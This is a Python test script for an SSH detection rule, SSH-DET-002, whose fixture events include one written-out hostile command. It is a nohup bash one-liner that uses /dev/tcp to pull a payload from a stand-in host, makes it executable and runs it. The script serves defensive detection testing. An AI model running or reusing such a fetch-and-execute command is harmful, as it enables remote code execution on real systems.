
import pandas as pd

from src.detection import detect_suspicious_command_execution


# Controlled test dataset
test_events = pd.DataFrame([
    {
        "ip": "192.168.1.100",
        "timestamp": "2025-01-01 10:00:00",
        "event_type": "exec_command",
        "command": (
            "nohup bash -c 'exec 6<>/dev/tcp/192.0.2.10/8080 "
            "&& cat 0<&6 > /tmp/test_payload "
            "&& chmod +x /tmp/test_payload "
            "&& /tmp/test_payload' &"
        )
    },
    {
        "ip": "192.168.1.101",
        "timestamp": "2025-01-01 10:01:00",
        "event_type": "exec_command",
        "command": "whoami"
    },
    {
        "ip": "192.168.1.102",
        "timestamp": "2025-01-01 10:02:00",
        "event_type": "exec_command",
        "command": "wget http://example.test/file -O /tmp/file"
    }
])

test_events["timestamp"] = pd.to_datetime(test_events["timestamp"])

# Run SSH-DET-002
alerts = detect_suspicious_command_execution(test_events)

print("===== SSH-DET-002 TEST =====")
print("Expected alerts: 1")
print("Actual alerts:", len(alerts))

if not alerts.empty:
    print("\nGenerated alerts:")
    print(alerts.to_string(index=False))

# Validate results
assert len(alerts) == 1, "ERROR: Unexpected number of alerts!"
assert alerts.iloc[0]["source_ip"] == "192.168.1.100", (
    "ERROR: The wrong IP was detected!"
)
assert alerts.iloc[0]["rule_id"] == "SSH-DET-002"

print("\nSUCCESS: All SSH-DET-002 tests passed!")
